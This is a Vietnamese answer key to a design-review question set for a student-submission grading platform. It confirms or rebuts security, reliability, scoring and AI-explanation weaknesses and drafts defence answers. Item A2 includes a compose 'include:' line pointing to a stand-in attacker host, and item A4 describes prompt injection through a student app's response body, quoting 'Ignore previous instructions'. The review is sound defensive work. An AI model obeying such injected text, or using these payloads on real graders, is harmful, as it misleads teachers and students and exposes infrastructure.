# Đáp án đối chiếu — bộ câu hỏi phản biện executor-service / AI explanation

File này trả lời từng câu trong `grading-security-capacity-qa.md` §3, dựa trên code đã verify. Mỗi câu ghi: **verdict** (XÁC NHẬN / BÁC BỎ / MỘT PHẦN), giải thích kỹ thuật, và gợi ý câu trả lời khi bảo vệ.

Ký hiệu mức độ nghiêm trọng: 🔴 cao · 🟡 trung · 🟢 thấp/thông tin.

---

## A. Bảo mật & cách ly

### A1. Zip bomb — `ArtifactService.unzip` không giới hạn kích thước giải nén 🔴

**XÁC NHẬN.** `unzip()` chỉ kiểm tra path traversal (`target.startsWith(destDir)`), giải nén tuần tự bằng `ZipInputStream.transferTo` — không đếm tổng byte uncompressed, không giới hạn số entry, không giới hạn file size đơn lẻ. Một zip vài trăm KB nén dữ liệu lặp có thể bung ra hàng chục GB vào `tempDir` (`/tmp/grading/<submissionId>/`) trên node disk.

*Câu trả lời:* "Đúng, hiện chưa có uncompressed-size cap — đây là gap thật. Fix đề xuất: đếm byte tích lũy trong vòng lặp `zis.transferTo`, vượt ngưỡng (vd 2GB) thì abort + xóa workDir; đồng thời giới hạn số entry và kích thước file nén đầu vào ngay từ `submission-service` (kiểm tra `object.size` trước khi cấp presigned URL)."

### A2. Compose `include:`/`extends:`/remote build — `rejectUnsafe` không bắt 🟡

**XÁC NHẬN.** `rejectUnsafe()` chỉ duyệt `services` map và check đúng 2 thứ: `privileged == true` và volume string chứa `docker.sock`. Nó không hề parse các key `include`, `extends`, `build` (context có thể là URL/git), `cap_add`, `network_mode`, `pid`/`ipc`/`uts` mode, `devices`, `security_opt`, `sysctls`. Compose `include: https://evil.com/base.yml` khiến DinD tự fetch resource ngoài — SSRF + supply chain.

*Câu trả lời:* "Filter hiện tại là blocklist tối thiểu, chưa phải parser chuẩn. Đề xuất chuyển sang allowlist: chỉ chấp nhận các key compose đã biết (image, build.context local, ports, environment, volumes với ràng buộc source), reject mọi key không nằm trong whitelist; cấm `include`/`extends`/remote context hoàn toàn."

### A3. Secret plaintext trong executor DB 🟡→🔴 (đã verify — nghiêm trọng hơn tưởng tượng)

**XÁC NHẬN, và tệ hơn mô tả ban đầu.** Kiểm tra kỹ `HttpStepExecutor.buildResult()` (dòng 450–511):

- `HttpLogService` **có** helper sanitize (`headersToJson` drop `authorization`/`cookie`/`x-api-key`/`x-gateway-secret`, `sanitizeUrl` redact presigned params) — **nhưng `buildResult` không dùng chúng**. Nó gọi `gson.toJson(reqHeaders)` / `gson.toJson(respHeaders)` trực tiếp.
- `GradingStepResult` lưu `requestHeaders`, `requestBody`, `responseHeaders`, `responseBody` **nguyên bản** vào `grading_step_results`; `HttpLog` cũng vậy (`cutForLog` chỉ truncate 20k, comment dòng 439 ghi rõ "operator-side log rows are NOT redacted").
- Hệ quả thực tế: step login `POST /login` với `Authorization` header hoặc body chứa password → **token/password nằm plaintext trong executor DB**; response login trả `accessToken` trong body → token JWT thật của app nằm trong `responseBody`/`extractedVariables` (extracted vars còn được serialize vào `extractedVariables` JSON).

`EvidenceRedactor` chỉ chạy ở `stepItem()` khi build payload gửi result-service — tức là redact cho **student-facing evidence**, còn **operator-side storage thì raw**.

*Câu trả lời:* "Đúng — headers/body lưu raw trong executor DB là gap thật, dù `EvidenceRedactor` bảo vệ được phía result-service. Hai hướng: (a) redact-at-write — gọi `EvidenceRedactor`/`headersToJson` ngay trong `buildResult` trước khi persist (mất khả năng debug đầy đủ, cần cân bằng); (b) chấp nhận raw ở operator DB nhưng siết access DB executor + retention policy, vì đây là dữ liệu chẩn đoán nội bộ. Quyết định phụ thuộc threat model: executor DB không expose ra ngoài nên rủi ro là lateral movement, không phải public leak."

### A4. Prompt injection qua dữ liệu bài nộp vào LLM 🟡

**XÁC NHẬN (giới hạn blast radius).** `PromptBuilder.buildUserPrompt` đưa `actualValue` (response body của app — do code SV kiểm soát), `errorMessage`, `stackTrace`, `dbQueryLogs` vào prompt. App độc có thể trả body chứa chỉ thị ("Ignore previous instructions...") → LLM có thể bị lái. Tuy nhiên output chỉ là `AiExplanationResultDto` (explanation), **không ảnh hưởng điểm số** — điểm đã chốt bởi `ScoreCalculator` trước đó. Rủi ro thực: GV đọc giải thích sai/lừa, hoặc output chứa nội dung độc hại hiển thị cho SV.

*Câu trả lời:* "Blast radius giới hạn ở lớp explanation — điểm số không qua LLM. Mitigation đề xuất: (a) input sanitization — đánh dấu rõ trong prompt rằng steps/actualValue là untrusted data, bọc trong delimiter; (b) output validation — schema cứng `AiExplanationResultDto`, giới hạn độ dài; (c) không đưa `stackTrace`/`dbQueryLogs` thô vào prompt student-view."

### A5. Webhook RustFS không verify signature 🟡

**XÁC NHẬN một phần.** `SubmissionWebhookController.handleRustFsWebhook` là route public (`permitAll` trong `SecurityConfig`), **không verify signature/token** của RustFS. Tuy nhiên `handleUploadComplete` lookup `submissionRepository.findByRustfsPath(objectName)` → attacker cần biết `objectName` hợp lệ dạng `submissions/<uuid>.zip`. Điểm yếu thực tế: **chính sinh viên biết objectName của mình** (presigned URL response trả về `objectName`) → SV có thể spam POST webhook với key của mình.

Điều gì xảy ra khi spam: `publishGradingIfNotStarted` chỉ chặn khi status đã `GRADING/DONE/FAILED`. Khi status còn `PENDING` (job chưa tạo xong hoặc job FAILED→reset), mỗi webhook publish thêm `GRADE_SUBMISSION`. Handler idempotent nhờ unique `submission_id`, **nhưng** nếu job đang `FAILED`, mỗi event trigger `resetGradingJobService.reset()` + `gradeAsync` → **SV tự spam re-grade miễn phí**, đốt capacity executor. Đây là DoS nội bộ có chủ đích.

*Câu trả lời:* "Webhook tin cậy network boundary (chỉ RustFS gọi được trong cluster) nhưng chưa verify signature — đúng là gap. objectName chứa UUID khó đoán nên external attacker khó khai thác, nhưng sinh viên biết objectName của mình nên spam re-grade là khả thi. Fix: thêm shared-secret header do RustFS notification config gắn vào, hoặc kiểm tra `record.getS3().getObject().getSize()` + đối chiếu ETag/lastModified với metadata đã lưu trước khi publish."

---

## B. Reliability pipeline

### B6. Consumer nuốt exception → mất event, submission kẹt PENDING vĩnh viễn 🔴

**XÁC NHẬN — đây là bug nghiêm trọng nhất trong nhóm reliability.** `WgsEventsConsumer.consume()` catch-all `Exception` → chỉ `log.error`, method return bình thường → với `enable-auto-commit: true` + `ack-mode: RECORD`, offset vẫn commit → **message bị ack mất**.

Kịch bản cụ thể: Kafka deliver `GRADE_SUBMISSION` → handler `gradingJobRepository.save()` throw (DB executor sập/timeout/lock) → exception lan ra consumer → bị nuốt → offset commit. Hệ quả: **không có row `grading_jobs` nào được tạo** → `StaleJobReaper` (chỉ quét bảng `grading_jobs`) không bao giờ thấy submission này → submission-service status mãi `PENDING`, không job, không log grading, không alert. Mất bài **im lặng**.

Tương tự: exception trong `UUID.fromString` (payload malformed) cũng bị nuốt — nhưng cái đó ít nghiêm trọng hơn vì payload xấu thì đúng là nên bỏ.

*Câu trả lời:* "Đúng — consumer không có DLQ và nuốt exception là anti-pattern. Fix đề xuất theo thứ tự: (a) catch exception → KHÔNG commit offset (để Kafka redeliver, cần `enable-auto-commit: false` + manual ack sau khi handler thành công); (b) sau N lần retry → publish sang topic `wgs-events-dlt` + alert; (c) tách biệt 'malformed message' (ack luôn) khỏi 'transient failure' (retry). Ngắn hạn có thể thêm reconciler: job nào submission PENDING > X phút mà không có grading_job → republish event."

### B7. `postResult` fail → job DONE nhưng không có result row 🟡

**MỘT PHẦN — may mắn là retry an toàn, nhưng tail-risk vẫn có.** Kiểm tra `ResultService.createResult()`: `replaceOrInsert()` đảm bảo **một live row per (submission, scope, plan)** — re-grade REPLACE row cũ, xóa step rows cũ. Vậy 3 lần retry của `postResult` **không tạo duplicate** — đây là điểm cộng lớn, trả lời được câu "retry có duplicate không".

Nhưng tail-risk còn: cả 3 attempt đều fail (result-service down lâu) → `log.warn` rồi thôi. Job executor đã `DONE`, submission đã patch `DONE`, nhưng result-service **không có row** → SV thấy bài "đã nộp/chấm xong" mà không có điểm; `ai-assistant` explain cũng 404 ("No grading results"). Không có cơ chế retry bền (không outbox, không reaper cho trạng thái này vì job đã DONE — reaper chỉ nhặt ACTIVE).

*Câu trả lời:* "Retry 3 lần được bảo vệ idempotent bởi `replaceOrInsert` ở result-service — không duplicate. Gap còn lại là tail-risk: report fail hoàn toàn thì trạng thái DONE không nhất quán với dữ liệu. Fix: transactional outbox (ghi intent report vào DB cùng transaction với job DONE, worker riêng đẩy result-service), hoặc trạng thái `REPORTING` trung gian để reaper/health-check nhặt."

### B8. Pod chết giữa RUNNING → job kẹt vĩnh viễn 🟡

**XÁC NHẬN (by design, có lý do nhưng là gap availability).** `StaleJobReaper` chủ động loại `RUNNING` khỏi ACTIVE list với comment rõ: "re-enqueueing a live RUNNING job double-grades it, and wall-clock alone cannot tell a live worker from a dead one". Nếu pod bị OOMKill/evict giữa chừng RUNNING → job ở `RUNNING` mãi → submission kẹt, chỉ cứu bằng `ResetGradingJobController` thủ công.

Điểm trừ thêm: khi pod chết, container compose mồ côi trong DinD **không được dọn** — `compose.stop()` trong try-with-resources không chạy khi JVM bị kill -9; Ryuk bị disable (`TESTCONTAINERS_RYUK_DISABLED=true`) nên không có gì dọn → container + port binding rác tích lũy trong `dind-storage` emptyDir, pod mới trên node khác thì không sao nhưng pod restart cùng node có thể đụng port.

*Câu trả lời:* "Trade-off có chủ đích: RUNNING không re-enqueue vì không phân biệt được live worker vs dead pod bằng wall-clock. Fix đúng là lease/heartbeat — job ghi `heartbeat_at` định kỳ, reaper chỉ re-enqueue RUNNING có heartbeat stale > N phút. Ngắn hạn: alert trên job RUNNING quá `executionTimeoutMs + startupTimeoutMs + margin` để con người reset."

### B9. Reaper `maxAttempts=3` bỏ rơi job xấu, không FAILED, không alert 🟡

**XÁC NHẬN.** Reaper filter `retryCount < maxAttempts`; job được submit thành công thì `retryCount++`. Job xấu (vd compose build luôn fail, artifact corrupt) cứ bị re-enqueue → fail → re-enqueue... hết 3 lần → reaper im lặng bỏ qua. Job nằm mãi ở `PENDING`/`FETCHING`/`BUILDING`, submission `PENDING`/`GRADING`, **không chuyển FAILED, không metric, không alert**. Sinh viên thấy "đang chấm" vĩnh viễn.

Biến thể: `gradeAsync` catch mọi exception → `log.warn("Grading failed before start")` → job không được set FAILED → cũng lọt vào vòng reaper.

*Câu trả lời:* "Đúng — sau maxAttempts job bị bỏ rơi thầm lặng. Fix: khi `retryCount` chạm max → chuyển job `FAILED` với errorMessage 'max reaper attempts exceeded' + postResult FAILED (để SV thấy kết quả thất bại thay vì chờ vô hạn) + metric/alert counter."

### B10. Race reaper vs handler / double-grading cùng submission 🟡

**MỘT PHẦN — có guard nhưng còn cửa sổ race.** Cơ chế idempotency:

- Unique constraint `submission_id` trên `grading_jobs` → 2 insert đồng thời chỉ 1 thắng, thua nhận `DataIntegrityViolationException` → skip (hoặc reset nếu FAILED).
- Consumer group `executor-group` + Kafka partition → cùng message không bị 2 pod consume (trừ rebalance edge).

**Nhưng** `grade()` (orchestrator) **không check status job trước khi chạy** — nó load job rồi `doGrade` luôn. Race thực tế: reaper re-enqueue job FETCHING-stale trong khi handler vừa reset+re-grade cùng job → 2 `gradeAsync` cùng `jobId` → 2 `doGrade` chạy song song **trên cùng `workDir = tempDir/<submissionId>`** → unzip/compose ghi đè lẫn nhau, 2 compose stack, `PortAllocator` claim 2 cặp port khác nhau → kết quả loạn, step results trộn. Cửa sổ hẹp (phải đúng lúc reaper scan + reset) nhưng tồn tại vì không có lock/guard `status` hay `SELECT FOR UPDATE`.

*Câu trả lời:* "Idempotency chính đến từ unique constraint + consumer group; tuy nhiên `grade()` thiếu status guard — đề xuất thêm check đầu `doGrade`: nếu job.status ∉ {PENDING, FETCHING cho re-enqueue} hoặc đã DONE/FAILED → return; tốt hơn là `UPDATE grading_jobs SET status='FETCHING' WHERE id=? AND status='PENDING'` (optimistic lock) để chỉ 1 worker thắng."

---

## C. Đúng đắn chấm điểm

### C11. Multi-plan scoring / `planId=null` 🟢

**GIẢI THÍCH ĐƯỢC — không mâu thuẫn, nhưng phức tạp.** Cơ chế thực tế:

- `planId` trong event: submission-service lưu `planId` lúc sinh viên nộp (có thể null = nộp cả assignment).
- Executor: `planId != null` → filter chỉ plan đó; `null` → chạy tất cả plans sort theo `sequenceOrder`. `ScoreCalculator.score()` tính trên **toàn bộ outcomes** → 1 điểm /10 duy nhất cho cả run.
- `postResult`: `planId=null` → result-service đặt `scope=FULL`, `planWeight=weightOf(plans,null)=1`; `planId` cụ thể → `scope=PLAN`.
- Result-service `replaceOrInsert` + `demoteLatestRivals`: 1 row live per (submission, scope, plan); **FULL supersedes mọi PLAN row cùng (student, assignment)** để tránh double-count; PLAN run chỉ demote plan của nó.

Điểm cần lưu ý khi trả lời: với FULL run, điểm /10 đã được tính trên weight của **tất cả steps mọi plan** — `planWeight=1` gửi kèm không phải "trọng số plan" mà chỉ là field placeholder; aggregation hiển thị do result-service/FE xử lý qua scope+latest flags.

*Câu trả lời:* "FULL run tạo 1 result row scope=FULL aggregate tất cả plans; PLAN run tạo row per-plan. Unique index + demoteLatestRivals đảm bảo không double-count khi 1 submission có cả 2 loại row. planWeight chỉ ý nghĩa với PLAN scope."

### C12. `autoInjectExtracts` heuristic "magic" 🟡

**XÁC NHẬN là heuristic có edge case.** Cơ chế: duyệt step ngược, step nào config chứa `${var}` mà `varSourceMap` không có producer đứng trước (`src >= i`) → tự thêm `extract{name: var, expression: "$." + varName}` vào step `i-1`. Rủi ro:

- Response step `i-1` không có field `$.varName` → extract miss → `VariableContext.put(name, "")` (fallback null→"") → step `i` substitute `${var}` = `""` → fail/assert sai một cách khó hiểu (vd `assertion expected X got ` trống).
- Biến dynamic `$UUID`/`$FAKER_*`/`app_port`/`db_port` được `collectVarRefs` nhặt luôn (vì pattern `\$\{([^}]+)}` match cả `$UUID`) → cố inject extract cho biến hệ thống? Kiểm tra: `varSourceMap` không chứa chúng, `src==null` → inject `extract $.​$UUID`?? — thực tế `resolveToken` xử lý `$`-prefix trước khi lookup map, nhưng autoInject có thể vẫn thêm extract thừa (vô hại nhưng bẩn). *Cần verify thêm nếu bị hỏi sâu.*
- Inject vào step `i-1` giả định step đó là HTTP step có response JSON — nếu `i-1` là DB step (không extract) thì extract entry vô nghĩa.

*Câu trả lời:* "Đây là convenience feature có trade-off: nó biến cấu hình thiếu extract thành cấu hình 'đoán'. Giảm thiểu hiện có: chỉ inject khi chưa có producer trước đó, `fallback` config cho extract, warn log khi extract fail. Đúng là nên document rõ hành vi này trong grading-config-reference và/hoặc thêm flag `auto_extract: false` per assignment để giảng viên tắt khi cần kiểm soát tuyệt đối."

### C13. `localhost:{app_port}` vs DB port — cơ chế port publish 🟢

**GIẢI THÍCH ĐƯỢC.** Hai container trong pod share network namespace → `localhost` của JVM app = `localhost` của DinD container. Compose publish `appPort:containerPort` → docker-proxy trong DinD bind trên interface của DinD container = pod localhost → `HttpStepExecutor` gọi `http://localhost:{app_port}` đúng. DB tương tự: `dbPort` publish → JDBC `localhost:{db_port}` qua `dialect.jdbcUrl`. `PortAllocator` claim port unique per job tránh clash; single-job gate đảm bảo không 2 job cùng pod tranh port.

*Câu trả lời:* "Port publish của compose xuất hiện trên pod localhost vì pod containers share netns; PortAllocator cấp dải port riêng cho app và DB; DB step đọc `db_port` từ VariableContext để build JDBC URL. Nếu hỏi 'port clash giữa 2 job' → single-job gate (1 thread/pod) + claim/release trong finally trả lời được."

---

## D. AI explanation

### D14. Cache AI explanation stale sau re-grade 🔴 (liên quan Câu 2 — cùng họ vấn đề)

**XÁC NHẬN.** Cache key = `(submission_id, category)` unique partial index — **không có version/invalidation theo result**. Kịch bản: SV nộp → chấm → explain (cache row A) → GV reset grading job, chấm lại → result-service `replaceOrInsert` REPLACE row điểm mới → nhưng `ai_explanations` vẫn trả row A cũ (`fromCache=true`) → SV/GV đọc phân tích của **kết quả cũ**.

Tương tự chiều ngược: nếu re-grade làm đổi pass/fail của step, explanation nói "step X fail do..." trong khi step giờ pass.

*Câu trả lời:* "Đúng — cache không invalidate theo result version. Fix đề xuất: (a) thêm `result_updated_at`/`result_id` vào cache key hoặc lưu `resultId` trong row rồi so với latest result khi đọc — stale thì regenerate; (b) submission-service/executor publish event 'result changed' → ai-service xóa cache row; (c) đơn giản nhất: lưu `completedAt` của result vào `ai_explanations` và coi cache hit chỉ khi khớp."

### D15. Race LLM call — check-then-act + unique index 🟡

**MỘT PHẦN — duplicate LLM call xảy ra nhưng không duplicate row.** Hai request `explainSubmission` đồng thời cùng submission: cả hai qua cache check (chưa có row) → cả hai build prompt + gọi LLM (tốn 2× token + latency) → cả hai `save` → unique index reject một → catch `DataIntegrityViolationException` → trả row của winner. Đúng như comment code mô tả.

Vậy: **data integrity OK** (không duplicate row), nhưng **cost/efficiency không OK** — không có per-submission lock nên N request đồng thời = N LLM call. Với LLM call vài giây-vài chục giây và token cost thật, spam POST endpoint (SV role) có thể burn quota.

*Câu trả lời:* "Integrity được đảm bảo bởi partial unique index + catch conflict → trả winner's row. Gap là efficiency: check-then-act không ngăn duplicate LLM call. Fix: per-submission lock (Redis lock hoặc `pg_advisory_xact_lock(submission_id)` trong transaction insert-sớm-một-row-'GENERATING' rồi update sau khi LLM xong) — vừa chống race vừa cho status 'đang phân tích' để request sau poll thay vì gọi LLM mới."

---

## E. Câu tổng hợp

### E16. "Sửa 1 thứ duy nhất trong 1 tuần?"

Tùy mục tiêu thuyết phục:

- **Nếu hội đồng nghiêng security**: siết `rejectUnsafe` + NetworkPolicy egress deny-all (trừ DNS + Feign endpoints) + `pids_limit`/`read_only`/`no-new-privileges` injection — vài ngày code, đóng được phần lớn attack surface rẻ nhất.
- **Nếu nghiêng reliability/UX**: consumer không nuốt exception (manual ack + DLT) + tách ngưỡng stale cho PENDING (~2 phút) + tăng `queueCapacity` — fix được cả mất-event lẫn deadline spike.
- **Câu trả lời mạnh nhất**: "consumer exception handling" vì nó là bug correctness (mất bài im lặng), không chỉ hardening.

### E17. "Tự chấm điểm yếu nhất hệ thống?"

Thứ tự trung thực theo mức độ:

1. **DinD privileged + filter compose-level bypass được** — risk cao nhất về blast radius (node compromise), dù xác suất khai thác cần SV đủ trình.
2. **Consumer nuốt exception → mất GRADE_SUBMISSION im lặng** — correctness bug, xảy ra khi DB chập chờn, không cần attacker.
3. **Queue 20 + reaper 30 phút** — UX tệ giờ deadline, nhưng không mất dữ liệu.
4. **Secret plaintext trong executor DB** — phụ thuộc threat model (DB nội bộ), cần policy retention/access rõ ràng.
5. **AI cache không invalidate + audience chung row** — đã phân tích ở Câu 2, leak đáp án 4/30 là bằng chứng thực tế.

---

## Bảng tổng hợp verdict

| # | Câu hỏi | Verdict | Mức độ |
|---|---|---|---|
| A1 | Zip bomb | Xác nhận | 🔴 |
| A2 | Compose include/extends bypass | Xác nhận | 🟡 |
| A3 | Secret plaintext executor DB | Xác nhận (headers/body raw, helper không được dùng) | 🔴 |
| A4 | Prompt injection vào LLM | Xác nhận, blast radius giới hạn | 🟡 |
| A5 | Webhook không verify + spam re-grade | Xác nhận một phần | 🟡 |
| B6 | Consumer nuốt exception → mất event | Xác nhận — bug nặng nhất | 🔴 |
| B7 | postResult fail → DONE không result | Một phần (retry idempotent, tail-risk còn) | 🟡 |
| B8 | RUNNING kẹt khi pod chết | Xác nhận by design + orphan containers | 🟡 |
| B9 | Reaper maxAttempts bỏ rơi job | Xác nhận | 🟡 |
| B10 | Race double-grading cùng workDir | Một phần (window hẹp, thiếu status guard) | 🟡 |
| C11 | Multi-plan scoring | Giải thích được (FULL/PLAN scope) | 🟢 |
| C12 | autoInjectExtracts heuristic | Xác nhận edge case | 🟡 |
| C13 | localhost port mechanism | Giải thích được | 🟢 |
| D14 | AI cache stale sau re-grade | Xác nhận | 🔴 |
| D15 | LLM race duplicate call | Một phần (integrity OK, cost không OK) | 🟡 |
